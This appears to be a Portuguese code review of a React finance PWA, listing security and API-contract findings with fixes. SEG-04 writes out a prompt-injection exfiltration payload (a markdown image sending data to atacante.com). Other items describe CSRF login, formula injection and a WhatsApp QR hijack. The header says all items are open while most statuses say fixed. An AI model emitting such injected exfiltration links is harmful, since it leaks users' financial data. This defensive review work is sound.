# Code review completo do frontend

- **Data:** 2026-12-11
- **Repositório:** `controle-financeiro-frontend` (React + TypeScript + Vite, PWA, Tailwind v4), branch `develop`
- **Natureza do documento:** consolidação de seis relatórios de revisão (cinco de leitura estática por área e um de inspeção das telas rodando). Nenhuma correção foi aplicada; todos os itens estão com Status = Aberto.

## 1. Escopo e método

### 1.1 Áreas revisadas

| Relatório (origem) | Escopo | Como foi feito |
|---|---|---|
| `financeiro` | `src/features/financeiro` (61 arquivos, ≈18.000 linhas) | Leitura estática; código de produção linha a linha, testes por título de caso. Nada executado. Contratos conferidos nos Contracts/validators do backend. |
| `features-b` | `features/cadastros`, `features/relatorios`, `features/dashboard` (73 arquivos, ≈13.500 linhas) | Leitura estática; produção linha a linha, parte dos testes só por estrutura. |
| `features-c` | importações WhatsApp, compras planejadas, conciliação, investimentos, segurança, planos, família, orçamento, agente, agenda, simulador, alertas, fechamento, pendências e `src/pages` (70 arquivos, ≈16.200 linhas) | Leitura estática; produção linha a linha, testes por estrutura. |
| `ui-base` | `src/components`, `src/shared`, `src/styles`, `src/layouts` (76 arquivos, ≈15.070 linhas) | Leitura estática + grep das 349 classes de `theme.css` + cálculo de contraste WCAG. Nada executado em navegador. |
| `core` | services, routes, store, hooks, types, security, app, constants e tudo fora de `src` (configs, `public/`, scripts, CI, docs, e2e) | Leitura estática + `npm ls`, `npm outdated`, `npm audit --omit=dev` (0 vulnerabilidades) e `vite build` local com saída fora do repositório. |
| `telas` | 49 rotas em desktop 1440x900 e mobile 390x844, com estados vazio, com dados, erro de API, modais, drawer, filtros, validação e chat (303 capturas) | App rodando em dev server contra backend local em modo Development e banco descartável; métricas automáticas de overflow, alvos < 44 px e fontes < 12 px. |

### 1.2 O que os relatórios declaram como NÃO avaliado

- **Tema claro:** não existe (app dark-only, sem `prefers-color-scheme`); nada a avaliar.
- **Login Google real**, fluxo real de convite/espaço (no modo Development `GET /familias/minha` retorna 404, então seletor de espaço e página Espaços aparecem em erro), resposta real do agente (LLM fake), bridge WhatsApp e importação de PDF.
- **Build de produção e service worker em execução:** as telas rodaram só no dev server; a parte PWA (`manifest.json`, `index.html`, `vite.config.ts`, `sw.js`) foi avaliada por leitura. O relatório `core` gerou o build localmente e inspecionou o `sw.js` resultante, mas não o executou em navegador.
- **Dispositivos reais:** nenhum teste em iPhone/Android físico; safe-area, teclado virtual e comportamento de download em iOS foram deduzidos do CSS/código.
- **Produção:** comportamento real de cookies no Safari, headers efetivos servidos pela hospedagem e efeito da CSP sobre a janela de impressão não foram verificados.
- **Runtime dos achados de contrato:** os achados de `financeiro` vêm só de leitura e grep; os que dependem de o backend ignorar/validar um campo estão marcados no item.
- **Testes:** o corpo dos arquivos de teste não foi revisado linha a linha em nenhuma área.
- **Documentação do repositório de infraestrutura:** não revisada.

### 1.3 Convenções deste documento

- **Caminhos** são relativos a `src/`, exceto os iniciados por `/` (raiz do repositório, ex.: `/index.html`, `/vercel.json`) e os prefixados por `backend:` (repositório `controle-financeiro-backend`, citado só para confirmar contrato).
- Abreviações: `fin/` = `features/financeiro/`; `FAF/` = `features/financeiro/financial-account-form/`.
- **Evidência visual:** quando houver, é citado apenas o nome do arquivo de captura (as imagens não fazem parte do repositório).
- **Severidade:** quando dois relatórios deram severidades diferentes ao mesmo problema, vale a maior (as divergências estão na seção 6). Itens vindos das seções "Limpeza", "Docs desatualizados" e "Propostas de layout" dos relatórios não tinham severidade na origem e foram registrados como BAIXO por convenção.
- **IDs** são estáveis: `SEG` segurança, `BUG` lógica, `API` integração com a API, `ARQ` arquitetura, `CC` clean code, `PERF` performance, `UX-W` layout/UX web, `UX-M` layout/UX mobile/PWA, `A11Y` acessibilidade, `TST` testes, `LMP` limpeza, `PROD` melhorias de produto/fluxo.

## 2. Resumo executivo

O núcleo técnico está acima da média para um projeto de um desenvolvedor: access token só em memória, refresh por cookie HttpOnly, cache isolado por sessão/workspace, rotas lazy com retry, service worker sem cache de API, CSP de produção sem inline script e zero vulnerabilidades em dependências de produção. A identidade visual é consistente nas telas principais e quase não há overflow horizontal (1 caso em 98 capturas).

Os riscos concentram-se em seis frentes:

1. **A tela promete e a API recebe outra coisa** (dado errado sem erro): rateio entre membros em contas a pagar vai com nome de campo errado (API-01), "dividir em mais meios de pagamento" nunca sai do modal (API-02), "Vou receber" do lançamento rápido grava a pessoa errada (API-03), filtros multi-seleção de relatórios enviam só o primeiro valor (API-04).
2. **Datas em UTC** (`toISOString()`): depois das 21h em Brasília, "hoje" vira amanhã em liquidação, compra no cartão, emissão, filtros, dashboard e lançamento rápido (BUG-01).
3. **Sessão e identidade:** refresh em cookie third-party (ARQ-01), nonce do login Google nunca validado (SEG-03), falha de rede no refresh desloga (BUG-07), histórico do chat em `localStorage` sem escopo (SEG-01), QR de pareamento do WhatsApp exposto a qualquer usuário (SEG-02).
4. **Números errados em relatórios** por fontes compartilhadas entre abas (BUG-10, BUG-11) e exportações que não correspondem à tela (BUG-23, BUG-08).
5. **Shell mobile/PWA:** FAB cobrindo conteúdo e ações (UX-M-01), bottom nav sem estado ativo (UX-M-02), alvos de toque de 28 px (UX-M-04), modais que não rolam (UX-M-05), header sob a status bar no iOS (UX-M-06), dashboard com ~9 telas de altura (UX-M-03).
6. **Dívida de base de UI:** ≈2.600 de 3.141 linhas de `theme.css` sem uso (LMP-01), CSS fora de layer anulando utilities do Tailwind (UX-W-04), ordenação "fantasma" em 5 tabelas (BUG-09), três famílias visuais convivendo (UX-W-17).

### 2.1 Contagem por severidade

| Severidade | Itens |
|---|---|
| CRÍTICO | 1 |
| ALTO | 29 |
| MÉDIO | 83 |
| BAIXO | 66 |
| **Total** | **179** |

Dos 66 itens BAIXO, 22 vêm de seções sem severidade na origem (limpeza, docs, propostas, notas) e receberam BAIXO por convenção (seção 1.3).

### 2.2 Contagem por tema

| Tema | Prefixo | CRÍTICO | ALTO | MÉDIO | BAIXO | Total |
|---|---|---|---|---|---|---|
| Segurança | SEG | 0 | 3 | 2 | 4 | 9 |
| Integração com a API (contratos) | API | 1 | 4 | 5 | 4 | 14 |
| Lógica / bugs | BUG | 0 | 11 | 29 | 10 | 50 |
| Arquitetura | ARQ | 0 | 1 | 3 | 0 | 4 |
| Clean code | CC | 0 | 0 | 0 | 8 | 8 |
| Performance | PERF | 0 | 0 | 8 | 1 | 9 |
| Layout e UX — Web | UX-W | 0 | 3 | 21 | 10 | 34 |
| Layout e UX — Mobile/PWA | UX-M | 0 | 6 | 7 | 5 | 18 |
| Acessibilidade | A11Y | 0 | 0 | 6 | 0 | 6 |
| Testes | TST | 0 | 0 | 1 | 3 | 4 |
| Limpeza de arquivos / CSS morto | LMP | 0 | 1 | 0 | 11 | 12 |
| Melhorias de produto / fluxo | PROD | 0 | 0 | 1 | 10 | 11 |
| **Total** | | **1** | **29** | **83** | **66** | **179** |

Os relatórios de origem somam 178 achados com severidade (30 + 27 + 37 + 33 + 19 + 32), além de listas de limpeza, docs desatualizados e propostas sem severidade. Após deduplicação, esses 178 viraram 157 itens; somados aos 22 itens sem severidade na origem, o documento tem 179. As fusões estão listadas na seção 6.

## 3. Achados

### 3.1 Segurança

#### SEG-01 — Histórico do chat do agente e filtros persistem em storage sem escopo de usuário/workspace e sobrevivem ao logout
**Severidade:** ALTO · **Status:** Corrigido nos PRs #505 e #510 (paliativo: histórico e `conversaId` do chat em chaves `agente-chat:{userId}:{espaço}:…`; no #510, filtros de listagem em `sessionStorage` passam a `filters:{userId}:{espaço}:{nome}` e visões salvas a `saved-views:{userId}:{espaço}:{módulo}` — helper comum `shared/user-scoped-storage.ts`; sem sessão nada é lido nem gravado; em `clearSession` — logout e sessão expirada — os filtros e as chaves antigas sem espaço são apagados; as visões salvas no formato novo, já isoladas por usuário e espaço, continuam disponíveis no próximo login. Segue pendente a troca do `localStorage` do chat pelo histórico do servidor, ver API-09) · **Origem:** features-c, core
- **Onde:** `features/agente/AgenteChatPage.tsx:13-14, 40, 43, 50-56, 96`; `store/auth-store.ts:54` (`clearSession` não limpa); `features/familia/FamiliaPage.tsx:93-95`; `hooks/usePersistedFilters.ts:7,16` (ex.: `filters:recorrencias` em `fin/RecurrenceListPage.tsx:43`); `hooks/useSavedViews.ts:13-15` (escopo por `userId`, sem workspace); `layouts/NeonLedgerLayout.tsx:156-158`.
- **Problema:** mensagens do chat (saldos, gastos, links de arquivos) e `conversaId` ficam nas chaves fixas `agente-chat-mensagens`/`agente-chat-conversaId` em `localStorage`; nada as remove no logout, na expiração de sessão ou na troca de espaço. Filtros persistidos em `sessionStorage` também têm chave fixa.
- **Impacto:** usuário B no mesmo navegador lê a conversa financeira de A e continua o mesmo `conversaId`; ao trocar de espaço, a conversa e os filtros (com IDs do espaço anterior) são reaplicados — listas vazias sem explicação e possível mistura de contexto entre tenants. Agrava: os links de arquivo persistidos apontam para `GET /api/v1/agente/arquivos/{fileId}/{nome}`, que é `[AllowAnonymous]` (`backend:AgenteController.cs:247-248`).
- **Correção:** paliativo imediato — prefixar as chaves com `userId:workspaceId` e removê-las em `clearSession`/troca de workspace. Definitivo — trocar o `localStorage` pelo histórico do servidor (`GET /agente/conversas`, já existente; ver API-09).

#### SEG-02 — QR de pareamento do bridge WhatsApp exposto a qualquer usuário autenticado
**Severidade:** ALTO · **Status:** Corrigido no PR #509; depende do backend #261 (o endpoint `qr` passa a exigir Administrador; a tela só mostra o pareamento a administradores, trata 403/429 sem repetir a requisição e usa texto de erro neutro. A rota `agente/whatsapp` segue aberta a todos os papéis, porque o vínculo do próprio número é de cada usuário) · **Origem:** features-c (texto do erro também em telas)
- **Onde:** `features/agente/WhatsappVinculoPage.tsx:12-23, 57-66, 84-92, 218`; `routes/router.tsx:126-128` (rota sem restrição de papel); `backend:PerfilWhatsappController.cs:94-100` (só `[Authorize]`).
- **Problema:** a seção "Parear WhatsApp" aparece para todo usuário de qualquer família e faz polling do QR do bridge, que é recurso único da instalação. A mensagem de erro expõe infraestrutura ("Verifique se o serviço está rodando no Railway", linha 60).
- **Impacto:** com o bridge desconectado, qualquer usuário logado (inclusive convidado "Visualizador" de outra família) escaneia o QR e passa a ser o número do bot, recebendo mensagens, comprovantes e áudios de todas as famílias.
- **Correção:** restringir o endpoint `qr` a papel de operador/dono da instalação no backend; esconder `WhatsappQrSection` para os demais (só "bot online/offline"); texto de erro neutro ("Não foi possível conectar ao WhatsApp agora. Tente novamente em instantes.").
- **Evidência:** `b-agente-whatsapp-mobile.png`.

#### SEG-03 — Login Google: `nonce` gerado e nunca validado; sem `state`
**Severidade:** ALTO · **Status:** Corrigido nos PRs #512 e #518; depende do backend #276 (PR #512: `state` e `nonce` aleatórios com `crypto.getRandomValues`; o callback recusa resposta sem login iniciado na aba, `state` diferente ou `nonce` do id_token diferente, consome os valores e tira o id_token da URL — fecha o login CSRF. PR #518: o callback envia `{ idToken, nonce }` a `POST /auth/google`; com o backend #276 o servidor confere o `nonce` com a claim assinada e aceita cada nonce uma única vez, fechando o replay de id_token capturado. O login usa o fluxo de redirecionamento do Google, não o Google Identity Services, então o nonce segue na URL de autorização. Authorization code + PKCE continua como melhoria futura) · **Origem:** core (ALTO), features-c (MÉDIO)
- **Onde:** `pages/LoginPage.tsx:11-23`; `pages/AuthCallbackPage.tsx:13-26` (remove `google_nonce` na linha 18 sem comparar); `services/http/auth-api.ts:17-18` (envia só `idToken`); no backend, `grep -i nonce` só encontra o WebPush.
- **Problema:** fluxo implícito (`response_type=id_token`, token no fragmento) sem verificação de nonce nem `state`; o callback aceita qualquer id_token válido para o client.
- **Impacto:** login CSRF (a vítima abre `/auth/callback#id_token=<token do atacante>` e passa a lançar dados na conta do atacante) e replay de id_token capturado em histórico/log/extensão até expirar.
- **Correção:** no callback, decodificar o payload do JWT e exigir `nonce === sessionStorage.google_nonce` (rejeitar sem nonce guardado); idealmente enviar o nonce ao backend para validar com a assinatura; melhor ainda, migrar para authorization code + PKCE.

#### SEG-04 — Imagens em markdown da LLM permitem exfiltração de dados por prompt injection
**Severidade:** MÉDIO · **Status:** Corrigido no PR #512 (`<img>` só para arquivos da própria API ou `data:image/` raster; imagem externa vira "[imagem externa bloqueada]"; links fora da API viram texto com o endereço; anexos com URL fora da API não são carregados) · **Origem:** features-c
- **Onde:** `features/agente/AgenteChatPage.tsx:197-209` (componente `img` renderiza qualquer `https://`).
- **Problema:** não há XSS, mas a resposta pode conter `![x](https://atacante.com/p?d=<dados>)`; o agente é alimentado por conteúdo não confiável (arquivo anexado, PDFs/mensagens do WhatsApp, descrições).
- **Impacto:** o navegador faz o GET ao renderizar a resposta, vazando saldo/transações. A CSP pode mitigar se `img-src` for restrito (hoje aceita `https:` — ver SEG-06).
- **Correção:** renderizar só URLs que comecem pela base da API (arquivos do agente) ou `data:`; para as demais, mostrar link de texto.

#### SEG-05 — `vercel.json`: headers incompletos, cache agressivo e catch-all devolvendo HTML 200
**Severidade:** MÉDIO · **Status:** Corrigido no PR #512 (rewrite para `index.html` exceto `/api/`, `/assets/` e `/icons/`; um `Cache-Control` por caminho, sem sobreposição de regras; `frame-ancestors 'none'`/`base-uri`/`object-src` e `Permissions-Policy` por header — a CSP completa segue no `<meta>`; build de produção na Vercel falha sem `VITE_API_BASE_URL` https; resposta HTML da API vira erro claro. Headers efetivos em produção não conferidos com `curl -I`) · **Origem:** core
- **Onde:** `/vercel.json:6-22`; `services/http/api-client.ts:26-28`; `/vite.config.ts:16`.
- **Problema:** (1) `Cache-Control: no-cache, no-store, must-revalidate` em `/(.*)` vale para ícones, manifest e `push-handler.js`; o cache imutável de `/assets` depende de a segunda regra sobrepor a primeira (header efetivo não verificado em produção); (2) CSP só via `<meta>` (sem `frame-ancestors`, sem relatório) e sem `Permissions-Policy`; (3) o rewrite catch-all devolve `index.html` com 200 para qualquer caminho, inclusive `/api/*` e chunks antigos em `/assets/*`.
- **Impacto:** se `VITE_API_BASE_URL` faltar no build, a API aponta para o próprio front, recebe HTML 200 e o app trata HTML como JSON sem erro claro.
- **Correção:** `curl -I` em produção para confirmar headers de `/assets/*`; CSP por header (mantendo a geração em `security/content-security-policy.ts`); `Permissions-Policy`; falhar o build de produção com `VITE_API_BASE_URL` vazio.

#### SEG-06 — CSP mais larga que o necessário
**Severidade:** BAIXO · **Status:** Corrigido no PR #516 · **Origem:** core
- **Onde:** `security/content-security-policy.ts:7,9-12`.
- **Problema:** `https://accounts.google.com` em `script-src`, `style-src`, `frame-src`, `connect-src` e `form-action`, mas o login é por redirect (`pages/LoginPage.tsx:44`) e não há Google Identity Services no código; `img-src ... https:` aceita qualquer host.
- **Impacto:** superfície desnecessária; `img-src` aberto viabiliza SEG-04.
- **Correção:** remover as entradas do Google e restringir `img-src` a `'self' data: https://*.googleusercontent.com` (testar avatar e login).

#### SEG-07 — Link de referência de compra planejada aceita qualquer esquema de URL
**Severidade:** BAIXO · **Status:** Corrigido no PR #516 · **Origem:** features-c
- **Onde:** `features/compras-planejadas/schemas.ts:19-21`; `features/compras-planejadas/ComprasPlanejadasListPage.tsx:137-141`.
- **Problema:** `z.string().url()` aceita `javascript:...`; o link é renderizado em `<a href>` para todos os membros.
- **Impacto:** mitigado hoje porque o React 19 bloqueia `javascript:` em `href`; fica como defesa em profundidade (o mesmo dado sai no export XLSX).
- **Correção:** refinar para `^https?://` no schema e no backend.

#### SEG-08 — CSV sem neutralizar fórmulas; XML sem filtrar caracteres de controle
**Severidade:** BAIXO · **Status:** Corrigido no PR #516 · **Origem:** ui-base
- **Onde:** `shared/export/workbook.ts:381-394` (`createCsvBlob`), `:45-52` (`xml()`).
- **Problema:** células iniciadas por `=`, `+`, `-`, `@` vão cruas para o CSV (descrições vêm de digitação, OCR e WhatsApp). No XLSX é seguro (`inlineStr`), mas caracteres de controle não são removidos.
- **Impacto:** injeção de fórmula ao abrir o CSV; XLSX que o Excel recusa.
- **Correção:** prefixar `'` em strings que começam com `= + - @ \t \r`; remover `[\u0000-\u0008\u000B\u000C\u000E-\u001F]` em `xml()`.

#### SEG-09 — Rotas administrativas sem guarda de papel no cliente
**Severidade:** BAIXO · **Status:** Corrigido no PR #516 (menu e rota de API keys exigem papel Membro via `RequirePapel`/`navigationForPapel`; `permissions` morto removido do store; papel desconhecido não esconde nada, o backend continua sendo a barreira) · **Origem:** core
- **Onde:** `routes/router.tsx:116-134` (`seguranca/api-keys`, `seguranca/llm`); `constants/navigation.ts:71-74`; `store/auth-store.ts:10,14,53` (`permissions`/`setPermissions` nunca preenchidos fora de teste); `routes/router.tsx:156` (`/acesso-negado` não usado por nenhum guard).
- **Problema:** menu e rota de API keys/LLM aparecem para todos; a proteção é só do backend.
- **Impacto:** usuário sem permissão vê telas que só falham ao salvar.
- **Correção:** expor o papel na sessão (o layout já recebe `meuPapel`) e esconder itens/redirecionar.

### 3.2 Integração com a API (contratos)

#### API-01 — Divisão entre membros em contas a pagar é ignorada pela API (nome de campo errado)
**Severidade:** CRÍTICO · **Status:** Corrigido no PR #497 · **Origem:** financeiro
- **Onde:** `fin/module-config.tsx:444-451` (`buildResponsaveisPayload`), usado em `:440`; contrato em `backend:ControleFinanceiro.Contracts/Financeiro/ContasPagar/ContasPagarContracts.cs:88-89`; teste que fixa o erro: `fin/module-config.test.tsx:407-414`.
- **Problema:** o payload de contas a pagar leva `responsaveisAdicionaisIds`/`valoresPorResponsavel`; o backend só conhece `PagadoresAdicionaisIds`/`ValoresPorPagador`. O tipo `ContaPagarPayload` não tem esses campos e o spread escapa da checagem do TypeScript. Contas a receber usam o nome certo (`:453-460`).
- **Impacto:** conta de R$ 300 com 3 membros (100 cada) vira UMA conta de R$ 300 só para o primeiro membro, sem erro. Não confirmado em runtime; depende de o desserializador ignorar campos desconhecidos (padrão do System.Text.Json).
- **Correção:** usar `pagadoresAdicionaisIds`/`valoresPorPagador` (unificar em `buildPagadoresPayload`) e corrigir o teste. Conferir em produção se há contas "com vários membros" que ficaram num só.

#### API-02 — "Dividir em mais meios de pagamento" não é enviado; tudo é baixado na primeira conta
**Severidade:** ALTO · **Status:** Corrigido no PR #504; depende do backend #258 · **Origem:** financeiro
- **Onde:** `fin/LiquidarModal.tsx:111, 119-130, 264-271`; `fin/module-config.tsx:596-605, 713-722`; `fin/FinancialAccountListPage.tsx:244-246`.
- **Problema:** `meiosPagamento` só existe no form e no modal; `config.liquidar` não o repassa e o backend não tem o campo. As linhas extras também não são validadas.
- **Impacto:** liquidar R$ 1.000 como 600 no banco A + 400 no B envia `valorLiquidacao: 1000`, `contaBancariaId: A` — saldos de A e B errados, sem aviso.
- **Correção:** implementar no backend e repassar o campo, ou remover o botão "Dividir…" até existir suporte.

#### API-03 — Lançamento rápido "Vou receber" envia o recebedor como pagador e descarta o pagador escolhido
**Severidade:** ALTO · **Status:** Corrigido no PR #505 (em receber, `recebedorId` = campo Recebedor e `pagadorId` = campo Pagador, inclusive em "Salvar e lançar outro"; duplicidade conferida pelo pagador. Dados já gravados com a pessoa trocada não foram corrigidos. No PR #510, o pré-preenchimento do reembolso — lançamento rápido e formulário completo — passa a inverter os papéis nos dois sentidos: quem pagou a conta de origem vira recebedor e quem recebeu vira pagador; antes, de contas a pagar, o reembolso saía com o recebedor original como recebedor) · **Origem:** ui-base
- **Onde:** `components/quick-launch/QuickLaunchButton.tsx:598-605` e cópia em `:691-698`; campos `:924-973`; `podeSalvar` `:445-454`; `:486-498`; `/contracts/openapi.json` (`CriarContaReceberRequest` tem `recebedorId` e `pagadorId`); `types/financeiro.ts:141`.
- **Problema:** no modo receber, o campo "Recebedor" (`pessoaId`) é enviado como `pagadorId`; o campo "Pagador" (`membroId`) é obrigatório mas não vai no payload; `recebedorId` nunca é enviado. O comentário em `:486-489` descreve outro mapeamento.
- **Impacto:** "Recebedor = Maria, Pagador = Empresa X" chega como `pagadorId = Maria`, `recebedorId = null`; relatórios por pessoa/membro e reembolso ficam com a pessoa trocada. O teste `QuickLaunchButton.test.tsx:353-380` não pega.
- **Correção:** em receber, `pagadorId: membroId` e `recebedorId: pessoaId`; incluir `recebedorId` em `ContaReceberPayload`; ajustar rótulos e `buildOnSuccess`; teste afirmando os dois ids. Confirmar com o backend qual lado é "membro da família" antes de mexer e avaliar correção de dados já gravados. Ver também BUG-12 e a contradição C-01 (seção 6).

#### API-04 — Filtros multi-seleção de relatórios enviam só o primeiro valor; filtro "Responsável" não troca de pessoa
**Severidade:** ALTO · **Status:** Corrigido no PR #502 (listas enviadas onde a API aceita — `statusCodigo` em lançamentos, `statusCodigos` em faturas, `statuses`/`prioridades` em compras; filtros de valor único com todas as opções marcadas deixam de filtrar; Previsões com várias origens/status filtra os itens no cliente; "Responsável"/"Cartão" trocam para a opção recém-marcada) · **Origem:** features-b
- **Onde:** `features/relatorios/use-report-data.ts:58, 64-65, 98, 106-107, 117-118, 135, 148` (`x[0]`); `features/relatorios/relatorios-components.tsx:30-49`; `features/relatorios/RelatoriosPage.tsx:457-463, 587-593, 759-765, 819-825, 867-873, 1008-1014, 1089-1095`.
- **Problema:** a UI permite marcar várias opções, mas a consulta usa apenas `[0]`; em "Responsável", ao marcar a segunda pessoa `v[0]` continua sendo a primeira.
- **Impacto:** Previsões com Origem "Recorrências" + "Parcelas" mostra só recorrências, com totais parciais e chip "2 selecionados"; Lançamentos "Pendente" + "Vencida" mostra só Pendente; para trocar de responsável é preciso desmarcar antes.
- **Correção:** seletor de valor único onde o backend aceita um valor; onde aceita lista (`statusCodigo`), enviar o array inteiro.

#### API-05 — CORS do backend não permite o header `X-Debug-User`: modo de desenvolvimento documentado não funciona entre origens
**Severidade:** ALTO · **Status:** Corrigido no backend (`develop`: CORS em Development/Testing passa a liberar o header de usuário de desenvolvimento e o de papel) · **Origem:** telas (correção no backend)
- **Onde:** `backend:ControleFinanceiro.Api/Extensions/AuthenticationServiceCollectionExtensions.cs:46`; `/.env.example` (`VITE_AUTH_MODE=development`, `VITE_DEVELOPMENT_USER_HEADER=X-Debug-User`).
- **Problema:** com front e API em portas diferentes, todo request falha no preflight ("Request header field x-debug-user is not allowed").
- **Impacto:** seguir o `.env.example` resulta em app inteiro com "Network Error"; os e2e (`/tests/e2e/*.spec.ts`) com login local dependem do mesmo caminho.
- **Correção:** em Development/Testing, acrescentar `authOptions.DevelopmentUserHeader` aos headers permitidos.
- **Evidência:** `error-api-offline-dashboard-desktop.png` e demais `error-api-offline-*`.

#### API-06 — Erros da API aparecem como "Request failed with status code 4xx"
**Severidade:** MÉDIO · **Status:** Corrigido no PR #512 (o interceptor troca `error.message` pela `message` do backend — com as mensagens por campo de `VALIDATION_ERROR` —, lê o JSON de erros em downloads `blob` e traduz timeout/rede; todas as telas listadas, que exibem `error.message`, passam a mostrar o motivo sem alteração de chamada. Helper comum `applyApiErrorToForm` para react-hook-form, usado nos cadastros; `applyServerValidationErrors` normaliza caminhos aninhados) · **Origem:** financeiro, features-c
- **Onde:** `FAF/useFinancialAccountForm.ts:246, 268, 317, 382, 410, 478, 493, 511`; `fin/FinancialAccountListPage.tsx:254, 266, 269`; `fin/FaturaDetailPage.tsx:105, 117, 134, 146, 167`; `fin/FaturasPage.tsx:161`; `fin/MovimentacoesPage.tsx:178`; `fin/RecurrenceListPage.tsx:54, 67`; `fin/RecurrenceDetailPage.tsx:77, 91, 105`; `features/investimentos/InvestimentosPage.tsx:123, 137, 279, 313, 531`; `features/planos/PlanosPage.tsx:105, 120, 288, 431`; `features/conciliacao/ConciliacaoDetailPage.tsx:53, 68, 173`; `features/conciliacao/ConciliacaoListPage.tsx:88`; `features/conciliacao/NovaConciliacaoModal.tsx:57`; `features/compras-planejadas/NovaCompraPlanejadaPage.tsx:145, 209`; `features/compras-planejadas/RealizarCompraPlanejadaPage.tsx:316, 354`; `features/compras-planejadas/ComprasPlanejadasListPage.tsx:124`; `features/importacoes-whatsapp/ImportacoesWhatsappPage.tsx:61`; `features/importacoes-whatsapp/ImportacaoWhatsappDetailPage.tsx:428`; `features/orcamento/pages/OrcamentoPage.tsx:229, 248`.
- **Problema:** usam `error.message`; o interceptor (`services/http/api-client.ts:83-113`) rejeita o `AxiosError` cru. A mensagem de negócio está em `response.data.message` e `getApiErrorMessage` (`services/http/api-error.ts:6`) já existe.
- **Impacto:** liquidar com data inválida, pagar fatura sem saldo, retirada maior que o saldo do plano, OFX em formato errado → texto técnico em inglês em vez do motivo.
- **Correção:** troca mecânica por `getApiErrorMessage(error)`; incluir a mensagem da API nos toasts e nos `catch {}` de importação.

#### API-07 — Timeout global de 10 s em uploads, reprocessamento por IA e POSTs não idempotentes
**Severidade:** MÉDIO · **Status:** Corrigido no PR #512 (timeout por tipo no interceptor: 10 s consultas, 30 s mutações, 120 s `multipart/form-data` e reprocessamento por IA; timeout de mutação avisa para verificar antes de repetir. Chave de idempotência e redução de imagem no cliente não foram feitas) · **Origem:** features-c, core
- **Onde:** `services/http/api-client.ts:121` (`timeout: 10000`); sem override em `services/http/anexos-api.ts:13-15` (usado em `features/compras-planejadas/NovaCompraPlanejadaPage.tsx:188`), `services/http/conciliacoes-api.ts:47` (`features/conciliacao/NovaConciliacaoModal.tsx:49`), `services/http/importacoes-whatsapp-api.ts:21-22, 29` (`reprocessar`), `services/http/financeiro-api.ts:172-175`, e em todos os POST de criação/liquidação.
- **Problema:** 10 s não cobre upload de alguns MB em rede móvel (a tela anuncia fotos de até 10 MB, `PlannedPurchasePhotos.tsx:11`); num POST, o servidor pode ter concluído quando o timeout estoura.
- **Impacto:** foto de 6–8 MB no 4G falha sempre; "Reprocessar IA" > 10 s mostra erro com o servidor ainda processando; "Liquidar"/"Criar conta" em cold start de 11 s → usuário repete → lançamento duplicado (sem chave de idempotência).
- **Correção:** 60–120 s para `multipart/form-data` e reprocessamento; 30 s para mutações com mensagem "não foi possível confirmar; verifique antes de repetir"; opcionalmente reduzir a imagem no cliente.

#### API-08 — Contratos escritos à mão apesar da regra "tipos gerados"
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 (anexos, fechamento, conciliação, pessoas, família, agente, planos, investimentos e importação de fatura derivados de `types/generated/api.ts`; anexos usavam `nomeArquivoOriginal`/`createdAtUtc`, que a API nunca enviou; `types/contracts-guard.test.ts` falha se um `*-api.ts` voltar a declarar `export interface`) · **Origem:** core
- **Onde:** `types/fechamento.ts:1-8`, `types/conciliacao.ts` (inteiro), `types/anexos.ts`, `services/http/agente-api.ts:3-64`, `services/http/pessoas-api.ts:3-23`, `services/http/financeiro-api.ts:42-80`, `services/http/planos-api.ts:4-10`, `services/http/investimentos-api.ts:31-37`.
- **Problema:** `AGENTS.md` e `docs/API_CONTRACT_IMPLEMENTATION.md` dizem que os modelos derivam de `types/generated/api.ts`; esses não derivam. `npm run contracts:check` só compara o gerado com o `contracts/openapi.json` versionado, não com o backend.
- **Impacto:** renomear um campo de `FechamentoMensal` ou do agente no backend passa em todos os gates e quebra em runtime.
- **Correção:** migrar para `ApiContract<Api.X>` como o restante.

#### API-09 — Chat não usa o streaming nem o histórico que o backend já oferece
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 (`agenteApi.perguntarStream` com `fetch` + `ReadableStream`, renovação de sessão em 401; progresso/texto parcial, botão Parar, reenvio mantendo o anexo e lista de conversas via `agente/conversas`) · **Origem:** features-c
- **Onde:** `features/agente/AgenteChatPage.tsx:62-88, 252-260`; `services/http/agente-api.ts:67-82`; `backend:AgenteController.cs:164, 192` (`perguntar-stream`), `:87, :118` (conversas).
- **Problema:** POST bloqueante com timeout de 120 s e só um spinner; nenhum uso de `perguntar-stream`, `agente/conversas` ou `EventSource` no front.
- **Impacto:** até 2 min sem progresso; em timeout a pergunta fica sem resposta, o anexo é perdido (`setArquivo(null)` na linha 68 antes do envio) e não há "tentar novamente" nem cancelamento.
- **Correção:** consumir o SSE com `fetch` + `ReadableStream` (precisa do header Authorization), exibindo texto parcial e eventos de ferramenta; botão "Parar" com `AbortController`; em erro, manter o anexo e oferecer reenvio.

#### API-10 — Mensagens de erro do backend chegam com caracteres corrompidos
**Severidade:** MÉDIO · **Status:** Corrigido (backend sem U+FFFD em `develop`; no PR #512 o front mostra a `message` do backend em todas as telas, ver API-06) · **Origem:** telas (correção no backend)
- **Onde:** `backend:ControleFinanceiro.Api/Controllers/FamiliasController.cs:46, 57, 68, 92, 104` (arquivo contém U+FFFD gravado; 8 ocorrências, só neste arquivo).
- **Problema:** arquivo salvo com encoding errado ("Convite n�o encontrado.", "Fam�lia n�o encontrada.").
- **Impacto:** a tela de convite — porta de entrada de um novo membro — mostra texto corrompido.
- **Correção:** regravar as strings em UTF-8.
- **Evidência:** `b-convite-mobile.png`, `b-convite-desktop.png`, `b-familia-mobile.png`.

#### API-11 — `agenteApi.obterInsights` desliga todo o tratamento de erro
**Severidade:** BAIXO · **Status:** Corrigido no PR #516 (`_silentError` declarado por module augmentation; insights com `_silentError` e timeout, sem `validateStatus`) · **Origem:** core
- **Onde:** `services/http/agente-api.ts:117-122` (`validateStatus: () => true` com `as never`); `services/http/api-client.ts:31,110` (`_silentError`).
- **Problema:** um 401 vira "sucesso": sem refresh nem retry, o card fica vazio. O `_silentError` do interceptor não é utilizável porque o tipo não é exportado.
- **Impacto:** card de insights vazio sem causa visível após expiração do token.
- **Correção:** declarar `_silentError` via module augmentation de `AxiosRequestConfig` e usá-lo com `try/catch`.

#### API-12 — Troca de workspace: cookie de refresh novo nunca é aceito e deixa token órfão
**Severidade:** BAIXO · **Status:** Parcial (PR #516: `selecionarWorkspace`/`criarWorkspace` com `withCredentials`; falta o backend usar no `FamiliasController` o mesmo `SameSite` do `AuthController` — hoje `Strict` fixo — ou deixar de emitir cookie nesse endpoint) · **Origem:** core (nota para o backend, sem severidade na origem)
